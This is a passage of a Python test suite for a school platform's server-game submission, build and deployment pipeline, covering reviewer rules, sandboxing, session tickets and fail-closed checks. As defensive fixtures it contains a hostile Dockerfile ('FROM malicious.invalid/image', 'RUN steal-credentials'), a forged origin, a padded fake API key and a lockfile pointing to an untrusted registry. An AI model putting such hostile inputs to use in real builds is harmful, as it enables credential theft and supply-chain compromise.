        self.assertEqual(invoker["members"], ["serviceAccount:think-grow-api-sa@schoolclassscorecheck.iam.gserviceaccount.com"])

        # Stage 6: Teacher Install & Rollback
        self.db.collection(MODULES_COLLECTION).document(self.install_id).delete()
        install_res = self.service.install_server_game(self.teacher_author, submission_id)
        self.assertTrue(install_res["success"])
        self.assertEqual(install_res["version"], "1.2.0")
        install_id = install_res["install_id"]

        module_snap = self.db.collection(MODULES_COLLECTION).document(install_id).get()
        self.assertTrue(module_snap.exists)
        self.assertEqual(module_snap.to_dict()["status"], "installed")

        # Version update to 1.3.0 and rollback verification
        files_v2 = valid_server_package_files({"version": "1.3.0"})
        v2_archive = make_zip(files_v2)
        sub_v2 = self.service.submit_server_game(self.teacher_author, {"package_base64": base64.b64encode(v2_archive).decode(), "privacy_confirmed": True})
        self.service.review_submission(self.teacher_reviewer, sub_v2["id"], {"decision": "approve_for_build"})
        self.build_and_finish(sub_v2["id"])
        self.service.approve_submission(self.teacher_reviewer, sub_v2["id"])
        self.deploy_and_finish(sub_v2["id"])

        install_v2_res = self.service.install_server_game(self.teacher_author, sub_v2["id"])
        self.assertEqual(install_v2_res["version"], "1.3.0")
        self.assertEqual(install_v2_res["previous_version"], "1.2.0")

        backup_snap = self.db.collection(BACKUP_COLLECTION).document(f"{install_id}__1.2.0").get()
        self.assertTrue(backup_snap.exists)
        self.assertEqual(backup_snap.to_dict()["version"], "1.2.0")

        rollback_res = self.service.rollback_server_game(self.teacher_author, install_id, {"target_version": "1.2.0"})
        self.assertTrue(rollback_res["success"])
        self.assertEqual(rollback_res["restored_version"], "1.2.0")

        restored_snap = self.db.collection(MODULES_COLLECTION).document(install_id).get()
        self.assertEqual(restored_snap.to_dict()["version"], "1.2.0")

    # --------------------------------------------------------------------------
    # 6. Invariant: Self-Review & Self-Approval Denied
    # --------------------------------------------------------------------------
    def test_self_review_and_self_approval_denied(self):
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]

        with self.assertRaises(IdentityError) as ctx:
            self.service.review_submission(self.teacher_author, submission_id, {"decision": "approve_for_build"})
        self.assertEqual(ctx.exception.code, "SUBMISSION_SELF_REVIEW_DENIED")

        self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})
        self.build_and_finish(submission_id)

        with self.assertRaises(IdentityError) as ctx:
            self.service.approve_submission(self.teacher_author, submission_id)
        self.assertEqual(ctx.exception.code, "SUBMISSION_SELF_REVIEW_DENIED")

    # --------------------------------------------------------------------------
    # 7. Invariant: Empty Reviewer List Blocks Review & Non-Reviewer Denied
    # --------------------------------------------------------------------------
    def test_reviewer_guards(self):
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]

        other_teacher = {"id": "teacher_other", "uid": "teacher_other_uid", "role": "teacher"}
        with self.assertRaises(IdentityError) as ctx:
            self.service.review_submission(other_teacher, submission_id, {"decision": "approve_for_build"})
        self.assertEqual(ctx.exception.code, "REVIEWER_PERMISSION_REQUIRED")

        with self.assertRaises(IdentityError) as ctx:
            self.service.review_submission(self.student, submission_id, {"decision": "approve_for_build"})
        self.assertEqual(ctx.exception.code, "TEACHER_REQUIRED")

        os.environ[REVIEWER_ENV_VAR] = ""
        with self.assertRaises(IdentityError) as ctx:
            self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})
        self.assertEqual(ctx.exception.code, "REVIEW_DISABLED_NO_REVIEWERS")

    # --------------------------------------------------------------------------
    # 8. Invariant: Builder Isolation Verification
    # --------------------------------------------------------------------------
    def test_builder_unverified_isolation_blocks_build_and_maintains_quarantine(self):
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]
        self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})

        os.environ[BUILD_ISOLATION_ENV_VAR] = "0"

        with self.assertRaises(IdentityError) as ctx:
            self.service.build_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(ctx.exception.code, "BUILD_ISOLATION_UNVERIFIED")

        snap = self.db.collection(SUBMISSION_COLLECTION).document(submission_id).get()
        doc = snap.to_dict()
        self.assertEqual(doc["status"], "build_failed")
        self.assertEqual(doc["quarantine_status"], "quarantined_build_blocked")
        self.assertFalse(doc["build"]["success"])

    # --------------------------------------------------------------------------
    # 9. Invariant: Disabled by Default Execution Blocks Deployment
    # --------------------------------------------------------------------------
    def test_server_games_disabled_blocks_deployment_and_session(self):
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]
        self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})
        self.build_and_finish(submission_id)
        self.service.approve_submission(self.teacher_reviewer, submission_id)

        os.environ[ENABLED_ENV_VAR] = "0"

        with self.assertRaises(IdentityError) as ctx:
            self.service.deploy_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(ctx.exception.code, "SERVER_GAMES_DISABLED")

        with self.assertRaises(IdentityError) as ctx:
            self.service.issue_game_session_ticket(self.student, "quiz-battle-srv", {"class_id": self.class_id})
        self.assertEqual(ctx.exception.code, "SERVER_GAMES_DISABLED")

    # --------------------------------------------------------------------------
    # 10. Scope-Limited Session Tickets, Class Authorization & Secret Fail-Closed
    # --------------------------------------------------------------------------
    def test_session_tickets_scope_binding_and_cross_access_denial(self):
        actor = {"id": "student_01", "role": "student"}
        payload = {"class_id": "class_science_5a", "version": "1.2.0", "room_code": "ROOM-123"}

        ticket_res = self.service.issue_game_session_ticket(actor, "quiz-battle-srv", payload, ttl_seconds=60)
        self.assertTrue(ticket_res["success"])
        token = ticket_res["ticket"]

        claims = self.service.verify_game_session_ticket(token, expected_game_id="quiz-battle-srv", expected_class_id="class_science_5a")
        self.assertEqual(claims["actor_id"], "student_01")
        self.assertEqual(claims["class_id"], "class_science_5a")
        self.assertEqual(claims["game_id"], "quiz-battle-srv")

        # Cross-class attack denied
        with self.assertRaises(IdentityError) as ctx:
            self.service.verify_game_session_ticket(token, expected_game_id="quiz-battle-srv", expected_class_id="class_math_6b")
        self.assertEqual(ctx.exception.code, "SCOPE_MISMATCH")

        # Cross-game attack denied
        with self.assertRaises(IdentityError) as ctx:
            self.service.verify_game_session_ticket(token, expected_game_id="other-game", expected_class_id="class_science_5a")
        self.assertEqual(ctx.exception.code, "SCOPE_MISMATCH")

        # Tampered ticket signature rejected
        parts = token.split(".")
        tampered_token = f"{parts[0]}.{'f' * 64}"
        with self.assertRaises(IdentityError) as ctx:
            self.service.verify_game_session_ticket(tampered_token, expected_game_id="quiz-battle-srv", expected_class_id="class_science_5a")
        self.assertEqual(ctx.exception.code, "SESSION_SIGNATURE_INVALID")

        # Expired ticket rejected
        expired_ticket = self.service.issue_game_session_ticket(actor, "quiz-battle-srv", payload, ttl_seconds=-1)
        with self.assertRaises(IdentityError) as ctx:
            self.service.verify_game_session_ticket(expired_ticket["ticket"], expected_game_id="quiz-battle-srv", expected_class_id="class_science_5a")
        self.assertEqual(ctx.exception.code, "EXPIRED_SESSION")

    def test_session_secret_unconfigured_fails_closed(self):
        """When session secret is unset, ticket issuance and verification must fail closed."""
        # Clear env var
        os.environ.pop(SESSION_SECRET_ENV_VAR, None)
        unconfigured_service = ServerGameService(self.db, self.bucket, session_secret="")
        actor = {"id": "student_01", "role": "student"}
        payload = {"class_id": "class_science_5a", "version": "1.2.0"}

        with self.assertRaises(IdentityError) as ctx:
            unconfigured_service.issue_game_session_ticket(actor, "quiz-battle-srv", payload)
        self.assertEqual(ctx.exception.code, "SESSION_SECRET_NOT_CONFIGURED")

        with self.assertRaises(IdentityError) as ctx:
            unconfigured_service.verify_game_session_ticket("dummy.token", expected_game_id="g1", expected_class_id="c1")
        self.assertEqual(ctx.exception.code, "SESSION_SECRET_NOT_CONFIGURED")

    def test_session_ticket_unauthorized_class_denied(self):
        """Students not belonging to the class or foreign teachers are denied ticket issuance."""
        # Non-member student
        foreign_student = {"id": "foreign_student_999", "role": "student"}
        payload = {"class_id": "class_science_5a", "version": "1.2.0"}
        with self.assertRaises(IdentityError) as ctx:
            self.service.issue_game_session_ticket(foreign_student, "quiz-battle-srv", payload)
        self.assertEqual(ctx.exception.code, "CLASS_ACCESS_DENIED")

        # Foreign teacher (does not own class)
        foreign_teacher = {"id": "teacher_foreign", "uid": "teacher_foreign_uid", "role": "teacher"}
        with self.assertRaises(IdentityError) as ctx:
            self.service.issue_game_session_ticket(foreign_teacher, "quiz-battle-srv", payload)
        self.assertEqual(ctx.exception.code, "CLASS_ACCESS_DENIED")

    def test_session_ticket_uninstalled_game_denied(self):
        """Requesting ticket for a game not installed in the class is denied."""
        actor = {"id": "student_01", "role": "student"}
        payload = {"class_id": "class_science_5a", "version": "1.2.0"}
        with self.assertRaises(IdentityError) as ctx:
            self.service.issue_game_session_ticket(actor, "uninstalled_random_game", payload)
        self.assertEqual(ctx.exception.code, "GAME_NOT_INSTALLED")

    # --------------------------------------------------------------------------
    # 11. Revocation Workflow
    # --------------------------------------------------------------------------
    def test_revocation_workflow(self):
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]
        self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})
        self.build_and_finish(submission_id)
        self.service.approve_submission(self.teacher_reviewer, submission_id)

        with self.assertRaises(IdentityError) as ctx:
            self.service.revoke_submission(self.teacher_author, submission_id, {"reason": "보안 결함 발견"})
        self.assertEqual(ctx.exception.code, "SUBMISSION_SELF_REVIEW_DENIED")

        revoke_res = self.service.revoke_submission(self.teacher_reviewer, submission_id, {"reason": "치명적 메모리 누수 발견으로 배포 철회"})
        self.assertEqual(revoke_res["status"], "revoked")
        self.assertEqual(revoke_res["revocation"]["revoked_by"], self.teacher_reviewer["uid"])

        audit_rows = list(self.db.collection(AUDIT_COLLECTION).stream())
        self.assertTrue(any(r.to_dict().get("action") == "server_game_revoke" for r in audit_rows))

    # --------------------------------------------------------------------------
    # 12. Backup Scope & Declarative Coverage
    # --------------------------------------------------------------------------
    def test_backup_scope_contains_server_game_submissions(self):
        self.assertIn("serverGameSubmissions", KNOWN_COLLECTIONS)
        self.assertTrue(any(rule.collection == "serverGameSubmissions" for rule in COLLECTION_RULES))
        self.assertIn("serverGameSubmissions", STORAGE_PREFIXES)
        self.assertEqual(STORAGE_PREFIXES["serverGameSubmissions"], "server-game-quarantine/")
        validate_coverage()

    # --------------------------------------------------------------------------
    # 13. Cloud Run Isolation Template Invariants
    # --------------------------------------------------------------------------
    def test_cloud_run_template_security_invariants(self):
        template_path = os.path.join(os.path.dirname(os.path.dirname(__file__)), "cloud", "run-server-game.template.yaml")
        self.assertTrue(os.path.exists(template_path), "run-server-game.template.yaml must exist")
        with open(template_path, "r", encoding="utf-8") as f:
            content = f.read()

        # 1. Untrusted dedicated service account
        self.assertIn("tg-game-runtime", content)
        # 2. gen2 gVisor sandbox
        self.assertIn("run.googleapis.com/execution-environment: gen2", content)
        # 3. IAM-authenticated ingress: only the API service account is granted invoker.
        self.assertIn("run.googleapis.com/ingress: all", content)
        self.assertNotIn("run.googleapis.com/vpc-access-connector", content)
        self.assertIn("run.googleapis.com/network-interfaces", content)
        self.assertIn("run.googleapis.com/vpc-access-egress: all-traffic", content)
        self.assertIn("thinkgrow-untrusted-game", content)
        # 4. Strict resource limits
        self.assertIn("cpu: '1.0'", content)
        self.assertIn("memory: 512Mi", content)
        self.assertIn("maxScale: '2'", content)
        self.assertIn("timeoutSeconds: 300", content)

    def test_server_runtime_network_configuration_fails_closed(self):
        with patch.dict(os.environ, {
            RUNTIME_NETWORK_ENV_VAR: "",
            RUNTIME_SUBNET_ENV_VAR: "",
            RUNTIME_NETWORK_ISOLATION_ENV_VAR: "0",
        }):
            with self.assertRaises(IdentityError) as context:
                render_server_game_template("schoolclassscorecheck", "us-central1", "quiz", "image@sha256:" + "a" * 64)
        self.assertEqual(context.exception.code, "SERVER_GAME_NETWORK_NOT_CONFIGURED")

    def test_server_runtime_v2_uses_direct_vpc_and_iam_boundary(self):
        _, descriptor = render_server_game_template(
            "schoolclassscorecheck", "us-central1", "quiz", "us-central1-docker.pkg.dev/schoolclassscorecheck/untrusted-games/quiz@sha256:" + "a" * 64)
        service = v2_service(descriptor)
        self.assertEqual(service["ingress"], "INGRESS_TRAFFIC_ALL")
        self.assertIs(service["invokerIamDisabled"], False)
        self.assertEqual(service["template"]["vpcAccess"], {
            "networkInterfaces": [{
                "network": "synthetic-untrusted-games",
                "subnetwork": "synthetic-us-central1-games",
                "tags": ["thinkgrow-untrusted-game"],
            }],
            "egress": "ALL_TRAFFIC",
        })

    # --------------------------------------------------------------------------
    # 14. HTTP Route Dispatch & Origin Verification
    # --------------------------------------------------------------------------
    def test_http_route_dispatch(self):
        class MockSettings:
            public_origin = "https://school.example.com"

        class MockIdentity:
            def __init__(self, actor):
                self.actor = actor
            def session(self, cookie):
                return self.actor

        identity_inst = MockIdentity(self.teacher_author)
        settings = MockSettings()

        # 1. GET /api/games/server-submissions
        h_get = MockHttpHandler(command="GET", path="/api/games/server-submissions")
        handled = dispatch_server_game_route(
            h_get, "/api/games/server-submissions",
            settings=settings,
            identity_provider=lambda: identity_inst,
            server_game_service_provider=lambda: self.service,
        )
        self.assertTrue(handled)
        self.assertEqual(h_get.sent_status, 200)
        self.assertIn("submissions", h_get.sent_json)

        # 2. POST with forbidden Origin
        h_bad_origin = MockHttpHandler(
            command="POST", path="/api/games/server-sessions/ticket",
            headers={"Origin": "https://evil-site.com"}, body={"class_id": self.class_id, "game_id": "quiz-battle-srv"}
        )
        handled = dispatch_server_game_route(
            h_bad_origin, "/api/games/server-sessions/ticket",
            settings=settings,
            identity_provider=lambda: identity_inst,
            server_game_service_provider=lambda: self.service,
        )
        self.assertTrue(handled)
        self.assertEqual(h_bad_origin.sent_status, 403)
        self.assertEqual(h_bad_origin.sent_json["code"], "ORIGIN_REJECTED")

        # 3. POST /api/games/server-sessions/ticket with valid Origin & authorized class
        h_ticket = MockHttpHandler(
            command="POST", path="/api/games/server-sessions/ticket",
            headers={"Origin": "https://school.example.com"},
            body={"class_id": self.class_id, "game_id": "quiz-battle-srv", "version": "1.2.0"}
        )
        handled = dispatch_server_game_route(
            h_ticket, "/api/games/server-sessions/ticket",
            settings=settings,
            identity_provider=lambda: identity_inst,
            server_game_service_provider=lambda: self.service,
        )
        self.assertTrue(handled)
        self.assertEqual(h_ticket.sent_status, 200)
        self.assertTrue(h_ticket.sent_json["success"])
        token = h_ticket.sent_json["ticket"]

        # 4. POST /api/games/server-sessions/verify
        h_verify = MockHttpHandler(
            command="POST", path="/api/games/server-sessions/verify",
            headers={"Origin": "https://school.example.com"},
            body={"ticket": token, "expected_game_id": "quiz-battle-srv", "expected_class_id": self.class_id}
        )
        handled = dispatch_server_game_route(
            h_verify, "/api/games/server-sessions/verify",
            settings=settings,
            identity_provider=lambda: identity_inst,
            server_game_service_provider=lambda: self.service,
        )
        self.assertTrue(handled)
        self.assertEqual(h_verify.sent_status, 200)
        self.assertTrue(h_verify.sent_json["valid"])

        # 5. Method Not Allowed (DELETE)
        h_del = MockHttpHandler(command="DELETE", path="/api/games/server-submissions")
        handled = dispatch_server_game_route(
            h_del, "/api/games/server-submissions",
            settings=settings,
            identity_provider=lambda: identity_inst,
            server_game_service_provider=lambda: self.service,
        )
        self.assertTrue(handled)
        self.assertEqual(h_del.sent_status, 405)
        self.assertEqual(h_del.sent_json["code"], "METHOD_NOT_ALLOWED")

    # --------------------------------------------------------------------------
    # 15. Fail-Closed Cloud Build / Run Clients & Student Entry Sandboxing
    # --------------------------------------------------------------------------
    def test_build_fails_closed_without_cloud_client(self):
        """When Cloud Build client is not configured, build must fail closed and maintain quarantine."""
        service_no_cloud = ServerGameService(self.db, self.bucket, session_secret=self.session_secret, cloud_client=None)
        files = valid_server_package_files()
        sub = service_no_cloud.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]
        service_no_cloud.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})

        with self.assertRaises(IdentityError) as ctx:
            service_no_cloud.build_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(ctx.exception.code, "BUILD_CLIENT_NOT_CONFIGURED")
        self.assertEqual(ctx.exception.status, 503)

        doc = self.db.collection(SUBMISSION_COLLECTION).document(submission_id).get().to_dict()
        self.assertEqual(doc["status"], "build_failed")
        self.assertEqual(doc["quarantine_status"], "quarantined_build_blocked")

    def test_deploy_fails_closed_without_cloud_client(self):
        """When Cloud Run client is not configured, deploy must fail closed."""
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]
        self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})
        self.build_and_finish(submission_id)
        self.service.approve_submission(self.teacher_reviewer, submission_id)

        service_no_cloud = ServerGameService(self.db, self.bucket, session_secret=self.session_secret, cloud_client=None)
        with self.assertRaises(IdentityError) as ctx:
            service_no_cloud.deploy_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(ctx.exception.code, "DEPLOYMENT_CLIENT_NOT_CONFIGURED")
        self.assertEqual(ctx.exception.status, 503)

    def test_deploy_fails_with_unresolved_placeholders(self):
        """If rendered Cloud Run template still contains placeholders, deploy fails closed."""
        files = valid_server_package_files()
        sub = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(),
            "privacy_confirmed": True,
        })
        submission_id = sub["id"]
        self.service.review_submission(self.teacher_reviewer, submission_id, {"decision": "approve_for_build"})
        self.build_and_finish(submission_id)
        self.service.approve_submission(self.teacher_reviewer, submission_id)

        # Corrupt approval record to have an unresolved image digest placeholder
        snap = self.db.collection(SUBMISSION_COLLECTION).document(submission_id).get()
        doc = snap.to_dict()
        doc["approval"]["build_artifact_digest"] = "REPLACE_WITH_APPROVED_IMAGE_DIGEST"
        snap.reference.set(doc)

        with self.assertRaises(IdentityError) as ctx:
            self.service.deploy_submission(self.teacher_reviewer, submission_id)
        self.assertEqual(ctx.exception.code, "UNRESOLVED_TEMPLATE_PLACEHOLDERS")
        self.assertEqual(ctx.exception.status, 500)

    def test_student_server_game_ticket_and_entry_route(self):
        """Student gets ticket and connects to game entry route with CSP sandbox."""
        class MockSettings:
            public_origin = "https://school.example.com"

        class MockIdentity:
            def __init__(self, actor):
                self.actor = actor
            def session(self, cookie):
                return self.actor

        # 1. Issue ticket for student
        ticket_res = self.service.issue_game_session_ticket(
            self.student, "quiz-battle-srv", {"class_id": self.class_id, "room_code": "ROOM-123"}
        )
        self.assertTrue(ticket_res["success"])
        ticket = ticket_res["ticket"]

        # 2. Dispatch connect GET request
        h_conn = MockHttpHandler(
            command="GET",
            path=f"/api/games/server-sessions/connect?ticket={ticket}",
            headers={"Origin": "https://school.example.com"}
        )
        handled = dispatch_server_game_route(
            h_conn, "/api/games/server-sessions/connect",
            settings=MockSettings(),
            identity_provider=lambda: MockIdentity(self.student),
            server_game_service_provider=lambda: self.service,
        )
        self.assertTrue(handled)
        self.assertEqual(h_conn.sent_status, 410)
        self.assertEqual(h_conn.wfile.getvalue(), b"")
        session = self.service.exchange_gateway_ticket({"ticket": ticket})
        self.assertEqual(session["role"], "student")
        self.assertEqual(session["class_id"], self.class_id)
        authorized = self.service.authorize_gateway({"session_id": session["session_id"], "session": session["session"]})
        self.assertEqual(authorized["origin"], self.runtime_snapshot["cloud_run_url"])
        self.assertEqual(authorized["context"]["actor_id"], self.student["id"])
        with self.assertRaises(IdentityError):
            self.service.exchange_gateway_ticket({"ticket": ticket})
        self.db.collection("gameRooms").document("quiz-battle-srv__" + self.class_id).update({"status": "stopped"})
        with self.assertRaises(IdentityError):
            self.service.authorize_gateway({"session_id": session["session_id"], "session": session["session"]})

    def publish(self, version="2.0.0", extra_files=None):
        files = valid_server_package_files({"version": version})
        files.update(extra_files or {})
        result = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(), "privacy_confirmed": True})
        self.service.review_submission(self.teacher_reviewer, result["id"], {"decision": "approve_for_build"})
        return result

    def build_and_finish(self, submission_id):
        """Start the build, then ask once for the (already finished) result."""
        self.service.build_submission(self.teacher_reviewer, submission_id)
        return self.service.check_build(self.teacher_reviewer, submission_id)

    def deploy_and_finish(self, submission_id):
        """Start the deployment, then ask once for the (already finished) result."""
        self.service.deploy_submission(self.teacher_reviewer, submission_id)
        return self.service.check_deploy(self.teacher_reviewer, submission_id)

    def test_missing_digest_and_failed_build_never_create_fake_artifacts(self):
        for status, missing, expected in [("FAILURE", False, "BUILD_NOT_SUCCESSFUL"), ("SUCCESS", True, "BUILD_DIGEST_MISSING")]:
            with self.subTest(status=status, missing=missing):
                submitted = self.publish()
                self.cloud_client.build_status, self.cloud_client.missing_digest = status, missing
                view = self.build_and_finish(submitted["id"])
                self.assertEqual(view["status"], "build_failed")
                stored = self.service._load_submission(submitted["id"])[1]
                self.assertEqual(stored["status"], "build_failed")
                self.assertEqual(stored["build"]["error_code"], expected)
                self.assertFalse(stored["build"]["success"])
                self.assertNotIn("build_artifact_digest", stored["build"])

    def test_large_or_renamed_files_do_not_bypass_key_scan(self):
        for filename in ("large-config.js", "unexpected.config"):
            files = valid_server_package_files()
            files[filename] = " " * (1024 * 1024 + 1) + "sk-proj-" + "a" * 40
            result = inspect_server_package(make_zip(files))
            self.assertFalse(result["valid"])
            self.assertTrue(any("OPENAI_API_KEY" in reason for reason in result["reasons"]))

    def test_disabled_execution_and_wrong_code_fail_even_with_valid_ticket(self):
        with self.assertRaises(IdentityError) as wrong_code:
            self.service.issue_game_session_ticket(self.student, "quiz-battle-srv", {"class_id": self.class_id, "room_code": "9999"})
        self.assertEqual(wrong_code.exception.code, "GAME_ROOM_CLOSED")
        ticket = self.service.issue_game_session_ticket(self.student, "quiz-battle-srv", {"class_id": self.class_id})["ticket"]
        os.environ[ENABLED_ENV_VAR] = "0"
        with self.assertRaises(IdentityError) as disabled:
            self.service.verify_game_session_ticket(ticket, expected_game_id="quiz-battle-srv", expected_class_id=self.class_id)
        self.assertEqual(disabled.exception.code, "SERVER_GAMES_DISABLED")

    def test_build_uses_revalidated_source_and_operator_recipe(self):
        submitted = self.publish(extra_files={"Dockerfile": "FROM malicious.invalid/image\nRUN steal-credentials", ".dockerignore": "server.js\n"})
        self.build_and_finish(submitted["id"])
        spec = next(row["payload"] for row in self.cloud_client.requests if row["host"] == "cloudbuild.googleapis.com")
        source = spec["source"]["storageSource"]
        self.assertEqual(source["bucket"], self.build_bucket.name)
        self.assertNotEqual(source["bucket"], self.bucket.name)
        self.assertIn("generation", source)
        self.assertIn("untrusted-game-build@", spec["serviceAccount"])
        self.assertIn("pool", spec["options"])
        context_bytes = self.build_bucket.upload_history[source["object"]][0]
        self.assertNotIn(source["object"], self.build_bucket.files)
        self.assertTrue(all(not name.startswith("server-game-builds/") for name in self.bucket.files))
        with tarfile.open(fileobj=io.BytesIO(context_bytes), mode="r:gz") as archive:
            recipe = archive.extractfile("Dockerfile").read().decode()
            self.assertNotIn("steal-credentials", recipe)
            self.assertIn("USER 10001:10001", recipe)
            self.assertIn("# syntax=us-central1-docker.pkg.dev/schoolclassscorecheck/server-game-base/docker/dockerfile@sha256:", recipe)
            self.assertIn('CMD ["node", "server.js"]', recipe)
            self.assertIn("@sha256:", recipe)
            self.assertIn("server-game-npm", recipe)
            self.assertIn("--replace-registry-host=always", recipe)
            self.assertNotIn("registry.npmjs.org", recipe)
        self.assertEqual(len(spec["steps"]), 2)
        self.assertIn("gcloud auth print-access-token", spec["steps"][0]["args"][-1])
        self.assertIn("@sha256:", spec["steps"][0]["name"])
        self.assertIn("@sha256:", spec["steps"][1]["name"])
        self.assertIn("--secret", spec["steps"][1]["args"])
        altered = self.publish()
        self.bucket.files[altered["storage_path"]] = (make_zip(valid_server_package_files({"version": "9.0.0"})), "application/zip")
        before = len(self.cloud_client.requests)
        with self.assertRaises(IdentityError) as context:
            self.service.build_submission(self.teacher_reviewer, altered["id"])
        self.assertEqual(context.exception.code, "BUILD_SOURCE_CHANGED")
        self.assertEqual(before, len(self.cloud_client.requests))

    def test_build_context_bucket_must_be_distinct(self):
        submitted = self.publish()
        same_bucket_service = ServerGameService(
            self.db, self.bucket, build_bucket=self.bucket, session_secret=self.session_secret,
            cloud_client=self.cloud_client)
        before = len(self.cloud_client.requests)
        with self.assertRaises(IdentityError) as context:
            same_bucket_service.build_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(context.exception.code, "BUILD_CONFIGURATION_REQUIRED")
        self.assertEqual(before, len(self.cloud_client.requests))

    def test_build_rejects_node_lockfile_that_bypasses_mirror(self):
        files = valid_server_package_files()
        files["package-lock.json"]["packages"] = {
            "node_modules/unsafe": {"resolved": "https://packages.example.invalid/unsafe.tgz"}}
        submitted = self.publish(extra_files={"package-lock.json": files["package-lock.json"]})
        with self.assertRaises(IdentityError) as context:
            self.service.build_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(context.exception.code, "UNTRUSTED_NODE_REGISTRY")

    def test_python_build_uses_authenticated_private_mirror(self):
        files = valid_server_package_files()
        files["manifest.json"]["runtime"] = {
            "type": "server", "engine": "python:3.12", "entrypoint": "python app.py",
            "port": 8080, "health_path": "/healthz",
        }
        files["manifest.json"]["lockfile"] = "requirements.txt"
        files.pop("package.json")
        files.pop("package-lock.json")
        files["requirements.txt"] = "flask==3.0.0 --hash=sha256:" + "e" * 64 + "\n"
        files["app.py"] = "print('synthetic')\n"
        submitted = self.service.submit_server_game(self.teacher_author, {
            "package_base64": base64.b64encode(make_zip(files)).decode(), "privacy_confirmed": True})
        self.service.review_submission(self.teacher_reviewer, submitted["id"], {"decision": "approve_for_build"})
        self.build_and_finish(submitted["id"])
        spec = next(row["payload"] for row in self.cloud_client.requests if row["host"] == "cloudbuild.googleapis.com")
        source = spec["source"]["storageSource"]
        context_bytes = self.build_bucket.upload_history[source["object"]][0]
        with tarfile.open(fileobj=io.BytesIO(context_bytes), mode="r:gz") as archive:
            recipe = archive.extractfile("Dockerfile").read().decode()
            ignore = archive.extractfile(".dockerignore").read().decode()
        self.assertIn("--isolated", recipe)
        self.assertIn("oauth2accesstoken:${token}@us-central1-python.pkg.dev", recipe)
        self.assertIn(".artifact_token", ignore)
        self.assertNotIn(source["object"], self.build_bucket.files)

    def test_unresolved_build_keeps_context_while_cloud_build_is_running(self):
        submitted = self.publish()
        self.cloud_client.build_status = "WORKING"
        self.service.build_submission(self.teacher_reviewer, submitted["id"])
        view = self.service.check_build(self.teacher_reviewer, submitted["id"])
        self.assertEqual(view["status"], "building")
        self.assertEqual(view["build_progress"], "WORKING")
        spec = next(row["payload"] for row in self.cloud_client.requests if row["host"] == "cloudbuild.googleapis.com")
        source = spec["source"]["storageSource"]
        self.assertIn(source["object"], self.build_bucket.files)

    # --------------------------------------------------------------------------
    # SGASYNC: build and deploy start quickly and are finished by status checks
    # --------------------------------------------------------------------------
    def build_context_objects(self):
        return [name for name in self.build_bucket.files if name.startswith("server-game-builds/")]

    def test_build_start_returns_building_with_job_and_keeps_context(self):
        submitted = self.publish()
        view = self.service.build_submission(self.teacher_reviewer, submitted["id"])
        self.assertEqual(view["status"], "building")
        self.assertIsNone(view["build"]["success"])
        stored = self.service._load_submission(submitted["id"])[1]
        job = stored["build_job"]
        self.assertRegex(job["build_id"], r"^[a-f0-9-]{36}$")
        self.assertTrue(job["image_tag"] and job["dockerfile"] and job["started_at"])
        self.assertIn(job["context_object"], self.build_bucket.files)
        self.assertIsInstance(job["context_generation"], int)
        self.assertEqual(len(self.cloud_client.build_posts()), 1)
        self.assertEqual(self.cloud_client.build_gets(), [])
        self.assertEqual([w for w in self.cloud_client.waits if w["host"] == "cloudbuild.googleapis.com"], [])
        self.assertIn("server_game_build_started", [r["action"] for r in self.db.collection(AUDIT_COLLECTION).rows.values()])

    def test_check_build_keeps_building_then_finishes_on_success(self):
        submitted = self.publish()
        self.cloud_client.build_sequence = ["WORKING", "SUCCESS"]
        self.service.build_submission(self.teacher_reviewer, submitted["id"])
        first = self.service.check_build(self.teacher_reviewer, submitted["id"])
        self.assertEqual(first["status"], "building")
        self.assertEqual(first["build_progress"], "WORKING")
        self.assertEqual(len(self.build_context_objects()), 1)
        second = self.service.check_build(self.teacher_reviewer, submitted["id"])
        self.assertEqual(second["status"], "built")
        self.assertTrue(second["build"]["success"])
        self.assertRegex(second["build"]["build_artifact_digest"], r"@sha256:[a-f0-9]{64}$")
        self.assertTrue(second["build"]["isolation_verified"])
        self.assertTrue(second["build"]["build_id"])
        stored = self.service._load_submission(submitted["id"])[1]
        self.assertIsNone(stored.get("build_job"))
        self.assertEqual(self.build_context_objects(), [])
        self.assertEqual(len(self.cloud_client.build_gets()), 2)
        # A late status question after the end is not an error and asks Cloud Build nothing.
        again = self.service.check_build(self.teacher_reviewer, submitted["id"])
        self.assertEqual(again["status"], "built")
        self.assertEqual(len(self.cloud_client.build_gets()), 2)

    def test_check_build_failure_is_recorded_without_exception(self):
